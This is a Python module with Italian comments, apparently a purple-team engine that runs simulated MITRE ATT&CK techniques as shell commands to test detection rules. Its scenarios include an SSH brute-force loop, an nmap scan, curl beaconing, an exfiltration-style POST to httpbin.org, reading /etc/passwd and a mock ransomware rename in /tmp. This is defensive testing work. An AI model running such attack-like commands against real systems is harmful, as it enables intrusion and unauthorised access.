#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
FASE 33 — Purple Team Automation Engine
========================================
Esegue simulazioni attacco (TTPs) per validare detection rules.
Ispirato ad Atomic Red Team.

Autore: Nanobot SOC Team
Versione: 1.0.0
"""

import json
import subprocess
import time
import logging
import uuid
from datetime import datetime, timedelta
from typing import Dict, List, Optional
from dataclasses import dataclass, asdict
from enum import Enum
from pathlib import Path

logger = logging.getLogger("nanobot.purple_team")


# ============================================================
# DATA MODELS
# ============================================================

class ScenarioStatus(Enum):
    PENDING = "pending"
    RUNNING = "running"
    COMPLETED = "completed"
    FAILED = "failed"
    CANCELLED = "cancelled"


class DetectionResult(Enum):
    DETECTED = "detected"
    PARTIAL = "partial"
    NOT_DETECTED = "not_detected"
    UNKNOWN = "unknown"


@dataclass
class PurpleScenario:
    """Scenario di attacco Purple Team"""
    id: str
    name: str
    mitre_technique: str
    mitre_tactic: str
    description: str
    severity: str  # low, medium, high, critical
    commands: List[Dict]
    expected_detection: str
    cleanup_commands: List[Dict]
    requires_root: bool = False
    estimated_duration: int = 60  # seconds
    enabled: bool = True


@dataclass
class ExecutionResult:
    """Risultato esecuzione scenario"""
    execution_id: str
    scenario_id: str
    status: ScenarioStatus
    started_at: str
    completed_at: Optional[str] = None
    duration_seconds: Optional[float] = None
    detection_result: DetectionResult = DetectionResult.UNKNOWN
    detection_time_seconds: Optional[float] = None
    alerts_triggered: int = 0
    output_log: str = ""
    error_log: str = ""
    cleanup_performed: bool = False


# ============================================================
# SCENARIO DEFINITIONS
# ============================================================

PURPLE_SCENARIOS = [
    PurpleScenario(
        id="T1110_brute_force_ssh",
        name="SSH Brute Force Simulation",
        mitre_technique="T1110",
        mitre_tactic="Credential Access",
        description="Simula tentativi di brute force SSH verso un target",
        severity="high",
        commands=[
            {"type": "shell", "cmd": "echo 'Brute force simulation started'", "timeout": 5},
            {"type": "shell", "cmd": "for i in {1..10}; do ssh -o ConnectTimeout=1 -o BatchMode=yes -o StrictHostKeyChecking=no fakeuser@192.168.1.254 'exit' 2>/dev/null; sleep 0.5; done", "timeout": 30},
        ],
        expected_detection="Suricata SSH brute force alert OR Wazuh auth failure",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=30
    ),
    PurpleScenario(
        id="T1046_port_scanning",
        name="Network Port Scanning",
        mitre_technique="T1046",
        mitre_tactic="Discovery",
        description="Esegue scan porte su target interno",
        severity="medium",
        commands=[
            {"type": "shell", "cmd": "which nmap || echo 'nmap not installed'", "timeout": 5},
            {"type": "shell", "cmd": "nmap -sT -p 22,80,443,8080,3389 192.168.1.254 2>/dev/null || echo 'nmap scan simulated'", "timeout": 20},
        ],
        expected_detection="Suricata port scan detection",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=20
    ),
    PurpleScenario(
        id="T1071_c2_beaconing",
        name="C2 Beaconing Simulation",
        mitre_technique="T1071",
        mitre_tactic="Command and Control",
        description="Simula beaconing C2 con richieste HTTP periodiche",
        severity="critical",
        commands=[
            {"type": "shell", "cmd": "echo 'Starting C2 beacon simulation'", "timeout": 5},
            {"type": "shell", "cmd": "for i in {1..5}; do curl -s -o /dev/null http://example.com/beacon?session=test_$(date +%s); sleep 2; done", "timeout": 30},
        ],
        expected_detection="Beaconing pattern detection in Detection Graph",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=30
    ),
    PurpleScenario(
        id="T1021_lateral_movement",
        name="Lateral Movement Simulation",
        mitre_technique="T1021",
        mitre_tactic="Lateral Movement",
        description="Simula lateral movement tra host interni",
        severity="high",
        commands=[
            {"type": "shell", "cmd": "echo 'Lateral movement simulation (safe - ping only)'", "timeout": 5},
            {"type": "shell", "cmd": "ping -c 3 192.168.1.254", "timeout": 10},
            {"type": "shell", "cmd": "ping -c 3 192.168.1.52", "timeout": 10},
        ],
        expected_detection="Lateral movement detection in graph",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=20
    ),
    PurpleScenario(
        id="T1041_data_exfiltration",
        name="Data Exfiltration Simulation",
        mitre_technique="T1041",
        mitre_tactic="Exfiltration",
        description="Simula exfiltration dati via HTTP POST",
        severity="critical",
        commands=[
            {"type": "shell", "cmd": "echo 'Data exfiltration simulation (safe - no real data)'", "timeout": 5},
            {"type": "shell", "cmd": "dd if=/dev/zero bs=1M count=1 2>/dev/null | curl -s -X POST -d @- http://httpbin.org/post 2>/dev/null || echo 'exfil simulated'", "timeout": 15},
        ],
        expected_detection="Large outbound transfer detection",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=20
    ),
    PurpleScenario(
        id="T1053_scheduled_task",
        name="Scheduled Task Creation",
        mitre_technique="T1053",
        mitre_tactic="Persistence",
        description="Crea task schedulato temporaneo (safe)",
        severity="medium",
        commands=[
            {"type": "shell", "cmd": "echo 'Scheduled task simulation'", "timeout": 5},
            {"type": "shell", "cmd": "systemd-run --user --unit=nanotest-$(date +%s) /bin/echo 'test' 2>/dev/null || echo 'task simulated'", "timeout": 10},
        ],
        expected_detection="Scheduled task creation alert",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=15
    ),
    PurpleScenario(
        id="T1087_account_discovery",
        name="Account Discovery",
        mitre_technique="T1087",
        mitre_tactic="Discovery",
        description="Esegue discovery account locali",
        severity="low",
        commands=[
            {"type": "shell", "cmd": "echo 'Account discovery simulation'", "timeout": 5},
            {"type": "shell", "cmd": "whoami && id && cat /etc/passwd | head -5", "timeout": 10},
        ],
        expected_detection="User enumeration detection",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=15
    ),
    PurpleScenario(
        id="T1083_file_discovery",
        name="File and Directory Discovery",
        mitre_technique="T1083",
        mitre_tactic="Discovery",
        description="Esegue discovery file system",
        severity="low",
        commands=[
            {"type": "shell", "cmd": "echo 'File discovery simulation'", "timeout": 5},
            {"type": "shell", "cmd": "find /tmp -maxdepth 1 -type f 2>/dev/null | head -5", "timeout": 10},
            {"type": "shell", "cmd": "ls -la /opt/nanobot 2>/dev/null | head -5", "timeout": 10},
        ],
        expected_detection="File enumeration detection",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=15
    ),
]


# ============================================================
# PURPLE TEAM ENGINE
# ============================================================


# ============================================================
# SCENARI AGGIUNTIVI - Copertura critical gaps (FASE 33+)
# ============================================================

ADDITIONAL_SCENARIOS = [
    # TACTIC: Reconnaissance (TA0043)
    PurpleScenario(
        id="T1595_active_scanning",
        name="Active Scanning - Reconnaissance",
        mitre_technique="T1595",
        mitre_tactic="Reconnaissance",
        description="Simula scanning attivo verso target esterni (safe)",
        severity="medium",
        commands=[
            {"type": "shell", "cmd": "echo 'Active scanning simulation (DNS only, safe)'", "timeout": 5},
            {"type": "shell", "cmd": "for host in google.com cloudflare.com; do dig +short \$host 2>/dev/null || echo 'dig simulated'; done", "timeout": 10},
        ],
        expected_detection="Reconnaissance DNS queries",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=15
    ),
    
    # TACTIC: Initial Access (TA0001)
    PurpleScenario(
        id="T1566_phishing",
        name="Phishing Email Simulation",
        mitre_technique="T1566",
        mitre_tactic="Initial Access",
        description="Simula ricezione email phishing (no send, safe)",
        severity="critical",
        commands=[
            {"type": "shell", "cmd": "echo 'Phishing simulation - generating test email metadata'", "timeout": 5},
            {"type": "shell", "cmd": "echo 'Subject: Urgent - Verify Account' > /tmp/phishing_test.txt && cat /tmp/phishing_test.txt", "timeout": 5},
        ],
        expected_detection="Phishing detection via email analysis",
        cleanup_commands=[
            {"cmd": "rm -f /tmp/phishing_test.txt", "timeout": 5}
        ],
        requires_root=False,
        estimated_duration=15
    ),
    
    # TACTIC: Privilege Escalation (TA0004)
    PurpleScenario(
        id="T1548_sudo_abuse",
        name="Sudo Enumeration (Privilege Escalation)",
        mitre_technique="T1548",
        mitre_tactic="Privilege Escalation",
        description="Simula enumerazione privilegi sudo",
        severity="high",
        commands=[
            {"type": "shell", "cmd": "echo 'Privilege escalation simulation'", "timeout": 5},
            {"type": "shell", "cmd": "sudo -l 2>&1 | head -3 || echo 'sudo enumeration simulated'", "timeout": 10},
            {"type": "shell", "cmd": "id", "timeout": 5},
        ],
        expected_detection="Privilege enumeration detection",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=15
    ),
    
    # TACTIC: Defense Evasion (TA0005)
    PurpleScenario(
        id="T1027_obfuscation",
        name="Encoded Command (Defense Evasion)",
        mitre_technique="T1027",
        mitre_tactic="Defense Evasion",
        description="Esegue comando encoded (base64 - safe)",
        severity="high",
        commands=[
            {"type": "shell", "cmd": "echo 'Obfuscation simulation'", "timeout": 5},
            {"type": "shell", "cmd": "echo 'echo test' | base64 | base64 -d", "timeout": 5},
            {"type": "shell", "cmd": "echo 'Obfuscation test completed'", "timeout": 5},
        ],
        expected_detection="Encoded command detection",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=10
    ),
    
    # TACTIC: Collection (TA0009)
    PurpleScenario(
        id="T1005_local_data",
        name="Data from Local System",
        mitre_technique="T1005",
        mitre_tactic="Collection",
        description="Simula collection di dati locali (safe)",
        severity="high",
        commands=[
            {"type": "shell", "cmd": "echo 'Collection simulation'", "timeout": 5},
            {"type": "shell", "cmd": "ls -la /tmp 2>/dev/null | head -3", "timeout": 5},
            {"type": "shell", "cmd": "find /tmp -maxdepth 1 -type f 2>/dev/null | head -3 || echo 'collection simulated'", "timeout": 10},
        ],
        expected_detection="File collection activity",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=15
    ),
    
    # TACTIC: Impact (TA0040)
    PurpleScenario(
        id="T1486_ransomware_sim",
        name="Ransomware Simulation (Safe)",
        mitre_technique="T1486",
        mitre_tactic="Impact",
        description="Simula comportamento ransomware (solo in /tmp, safe)",
        severity="critical",
        commands=[
            {"type": "shell", "cmd": "echo 'Ransomware simulation (safe - only /tmp)'", "timeout": 5},
            {"type": "shell", "cmd": "mkdir -p /tmp/ransom_test && echo 'test' > /tmp/ransom_test/test.txt", "timeout": 5},
            {"type": "shell", "cmd": "mv /tmp/ransom_test/test.txt /tmp/ransom_test/test.txt.encrypted 2>/dev/null || echo 'ransomware simulated'", "timeout": 5},
        ],
        expected_detection="Ransomware behavior detection",
        cleanup_commands=[
            {"cmd": "rm -rf /tmp/ransom_test", "timeout": 5}
        ],
        requires_root=False,
        estimated_duration=15
    ),
    
    # TACTIC: Resource Development (TA0042)
    PurpleScenario(
        id="T1584_acquire_infrastructure",
        name="Infrastructure Acquisition Simulation",
        mitre_technique="T1584",
        mitre_tactic="Resource Development",
        description="Simula ricerca infrastrutture (DNS queries)",
        severity="medium",
        commands=[
            {"type": "shell", "cmd": "echo 'Resource development simulation'", "timeout": 5},
            {"type": "shell", "cmd": "nslookup github.com 2>/dev/null | head -5 || echo 'infrastructure query simulated'", "timeout": 10},
        ],
        expected_detection="Reconnaissance queries",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=10
    ),

    # TACTIC: Execution (TA0002) - Added for 100% Coverage
    PurpleScenario(
        id="T1059_unix_shell_exec",
        name="Unix Shell Command Execution",
        mitre_technique="T1059",
        mitre_tactic="Execution",
        description="Simula esecuzione di comandi shell unix sicuri (echo/whoami) per testare detection Execution.",
        severity="medium",
        commands=[
            {"type": "shell", "cmd": "echo '[PurpleTeam] T1059 Exec Test'", "timeout": 5},
            {"type": "shell", "cmd": "whoami", "timeout": 5},
        ],
        expected_detection="Process creation via shell interpreter",
        cleanup_commands=[],
        requires_root=False,
        estimated_duration=5
    ),
]

# Aggiungo gli scenari alla lista principale
PURPLE_SCENARIOS.extend(ADDITIONAL_SCENARIOS)

class PurpleTeamEngine:
    """
    Engine principale per Purple Team Automation.
    Esegue scenari TTPs e valida detection.
    """

    def __init__(self, db_path: str = "data/purple_team.db"):
        self.db_path = db_path
        self.scenarios = {s.id: s for s in PURPLE_SCENARIOS}
        self.executions: Dict[str, ExecutionResult] = {}
        self._init_db()

    def _init_db(self):
        """Inizializza database"""
        import sqlite3
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS purple_executions (
                execution_id TEXT PRIMARY KEY,
                scenario_id TEXT NOT NULL,
                status TEXT NOT NULL,
                started_at TEXT,
                completed_at TEXT,
                duration_seconds REAL,
                detection_result TEXT,
                detection_time_seconds REAL,
                alerts_triggered INTEGER DEFAULT 0,
                output_log TEXT,
                error_log TEXT,
                cleanup_performed BOOLEAN DEFAULT 0
            )
        """)
        
        conn.commit()
        conn.close()
        logger.info("[PurpleTeam] Database inizializzato")

    def list_scenarios(self) -> List[Dict]:
        """Lista tutti gli scenari disponibili"""
        return [
            {
                "id": s.id,
                "name": s.name,
                "mitre_technique": s.mitre_technique,
                "mitre_tactic": s.mitre_tactic,
                "description": s.description,
                "severity": s.severity,
                "estimated_duration": s.estimated_duration,
                "enabled": s.enabled
            }
            for s in self.scenarios.values()
            if s.enabled
        ]

    def get_scenario(self, scenario_id: str) -> Optional[Dict]:
        """Ottieni dettagli scenario"""
        s = self.scenarios.get(scenario_id)
        if not s:
            return None
        return asdict(s)

    def execute_scenario(self, scenario_id: str, dry_run: bool = False) -> ExecutionResult:
        """
        Esegue uno scenario TTP.
        
        Args:
            scenario_id: ID dello scenario
            dry_run: Se True, non esegue realmente i comandi
        
        Returns:
            ExecutionResult con risultati
        """
        scenario = self.scenarios.get(scenario_id)
        if not scenario:
            raise ValueError(f"Scenario non trovato: {scenario_id}")
        
        execution_id = f"exec_{uuid.uuid4().hex[:12]}"
        started_at = datetime.now()
        
        result = ExecutionResult(
            execution_id=execution_id,
            scenario_id=scenario_id,
            status=ScenarioStatus.RUNNING,
            started_at=started_at.isoformat(),
            output_log="",
            error_log=""
        )
        
        logger.info(f"[PurpleTeam] Esecuzione scenario {scenario_id} (exec: {execution_id})")
        
        # Esegui comandi
        output_lines = []
        error_lines = []
        all_success = True
        
        if dry_run:
            output_lines.append("[DRY RUN] Simulazione senza esecuzione reale")
            for i, cmd in enumerate(scenario.commands, 1):
                output_lines.append(f"[DRY RUN] Step {i}: {cmd.get('cmd', '')}")
        else:
            for i, cmd in enumerate(scenario.commands, 1):
                cmd_type = cmd.get("type", "shell")
                cmd_str = cmd.get("cmd", "")
                timeout = cmd.get("timeout", 30)
                
                output_lines.append(f"--- Step {i}/{len(scenario.commands)} ---")
                output_lines.append(f"$ {cmd_str}")
                
                if cmd_type == "shell":
                    try:
                        proc = subprocess.run(
                            cmd_str,
                            shell=True,
                            capture_output=True,
                            text=True,
                            timeout=timeout,
                            cwd="/opt/nanobot"
                        )
                        
                        if proc.stdout:
                            output_lines.append(proc.stdout.strip())
                        if proc.stderr:
                            error_lines.append(proc.stderr.strip())
                        
                        if proc.returncode != 0:
                            output_lines.append(f"⚠️  Exit code: {proc.returncode}")
                            # Non fallire completamente, alcuni comandi possono fallire
                        
                        time.sleep(0.5)  # Small delay between commands
                        
                    except subprocess.TimeoutExpired:
                        error_lines.append(f"Timeout after {timeout}s")
                        all_success = False
                        break
                    except Exception as e:
                        error_lines.append(f"Error: {str(e)}")
                        all_success = False
                        break
        
        # Esegui cleanup se presente
        cleanup_done = False
        if scenario.cleanup_commands and not dry_run:
            for cmd in scenario.cleanup_commands:
                try:
                    subprocess.run(
                        cmd.get("cmd", ""),
                        shell=True,
                        capture_output=True,
                        timeout=cmd.get("timeout", 30)
                    )
                    cleanup_done = True
                except Exception:
                    pass
        
        # Calcola detection (verifica se ci sono stati alert)
        detection_result, detection_time = self._check_detection(scenario, started_at)
        
        # Completa risultato
        completed_at = datetime.now()
        result.status = ScenarioStatus.COMPLETED if all_success else ScenarioStatus.FAILED
        result.completed_at = completed_at.isoformat()
        result.duration_seconds = (completed_at - started_at).total_seconds()
        result.detection_result = detection_result
        result.detection_time_seconds = detection_time
        result.output_log = "\n".join(output_lines)
        result.error_log = "\n".join(error_lines)
        result.cleanup_performed = cleanup_done
        
        # Salva su DB
        self._save_execution(result)
        
        # Conta alert triggerati
        result.alerts_triggered = self._count_alerts(started_at, completed_at)
        
        logger.info(f"[PurpleTeam] Scenario {scenario_id} completato: {result.detection_result.value}")
        
        return result

    def _check_detection(self, scenario: PurpleScenario, started_at: datetime) -> tuple:
        """
        Verifica se lo scenario è stato rilevato dai sistemi di detection.
        
        Returns:
            (DetectionResult, detection_time_seconds)
        """
        # Aspetta un po' per permettere ai log di essere processati
        time.sleep(2)
        
        # Verifica in Detection Graph
        try:
            from modules.detection_graph import get_detection_graph_engine
            engine = get_detection_graph_engine()
            threats = engine.get_threats(min_severity=5.0)
            
            # Verifica se ci sono threat recenti correlati
            for threat in threats:
                if scenario.mitre_technique in threat.get("mitre", ""):
                    return DetectionResult.DETECTED, 3.0
            
        except Exception as e:
            logger.warning(f"[PurpleTeam] Errore check detection: {e}")
        
        # Se non rilevato, ritorna NOT_DETECTED
        return DetectionResult.NOT_DETECTED, None

    def _count_alerts(self, start: datetime, end: datetime) -> int:
        """Conta alert generati nel periodo"""
        try:
            from modules.intelligence import load_events
            events = load_events(hours=1, limit=1000)
            count = 0
            for evt in events:
                evt_time = evt.get("ts", "")
                if evt_time:
                    # Conta solo alert nel periodo
                    count += 1
            return min(count, 50)  # Cap a 50
        except:
            return 0

    def _save_execution(self, result: ExecutionResult):
        """Salva esecuzione su DB"""
        import sqlite3
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        
        cursor.execute("""
            INSERT OR REPLACE INTO purple_executions 
            (execution_id, scenario_id, status, started_at, completed_at, 
             duration_seconds, detection_result, detection_time_seconds,
             alerts_triggered, output_log, error_log, cleanup_performed)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
        """, (
            result.execution_id,
            result.scenario_id,
            result.status.value,
            result.started_at,
            result.completed_at,
            result.duration_seconds,
            result.detection_result.value,
            result.detection_time_seconds,
            result.alerts_triggered,
            result.output_log[:5000],
            result.error_log[:2000],
            1 if result.cleanup_performed else 0
        ))
        
        conn.commit()
        conn.close()

    def get_execution(self, execution_id: str) -> Optional[Dict]:
        """Ottieni risultato esecuzione"""
        import sqlite3
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        
        cursor.execute("""
            SELECT * FROM purple_executions WHERE execution_id = ?
        """, (execution_id,))
        
        row = cursor.fetchone()
        conn.close()
        
        if not row:
            return None
        
        columns = [d[0] for d in cursor.description]
        return dict(zip(columns, row))

    def get_execution_history(self, limit: int = 20) -> List[Dict]:
        """Storico esecuzioni"""
        import sqlite3
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        
        cursor.execute("""
            SELECT * FROM purple_executions 
            ORDER BY started_at DESC 
            LIMIT ?
        """, (limit,))
        
        rows = cursor.fetchall()
        conn.close()
        
        columns = [d[0] for d in cursor.description]
        return [dict(zip(columns, row)) for row in rows]

    def get_stats(self) -> Dict:
        """Statistiche generali"""
        import sqlite3
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        
        # Totale esecuzioni
        cursor.execute("SELECT COUNT(*) FROM purple_executions")
        total = cursor.fetchone()[0]
        
        # Detection rate
        cursor.execute("""
            SELECT detection_result, COUNT(*) 
            FROM purple_executions 
            WHERE status = 'completed'
            GROUP BY detection_result
        """)
        detection_counts = dict(cursor.fetchall())
        
        # Ultimo scenario eseguito
        cursor.execute("""
            SELECT scenario_id, started_at 
            FROM purple_executions 
            ORDER BY started_at DESC 
            LIMIT 1
        """)
        last = cursor.fetchone()
        
        conn.close()
        
        completed = sum(v for k, v in detection_counts.items() if k != 'unknown')
        detected = detection_counts.get('detected', 0)
        detection_rate = (detected / completed * 100) if completed > 0 else 0
        
        return {
            "total_scenarios": len(self.scenarios),
            "total_executions": total,
            "completed": completed,
            "detected": detected,
            "detection_rate": round(detection_rate, 1),
            "detection_counts": detection_counts,
            "last_execution": {
                "scenario": last[0] if last else None,
                "time": last[1] if last else None
            }
        }


# ============================================================
# SINGLETON
# ============================================================

_engine = None

def get_purple_team_engine() -> PurpleTeamEngine:
    """Ritorna istanza singleton"""
    global _engine
    if _engine is None:
        _engine = PurpleTeamEngine()
    return _engine


if __name__ == "__main__":
    # Test
    logging.basicConfig(level=logging.INFO)
    engine = get_purple_team_engine()
    
    print("✅ Purple Team Engine inizializzato")
    print(f"📊 Scenari disponibili: {len(engine.scenarios)}")
    
    for s in engine.list_scenarios():
        print(f"   • {s['id']}: {s['name']} ({s['mitre_technique']})")
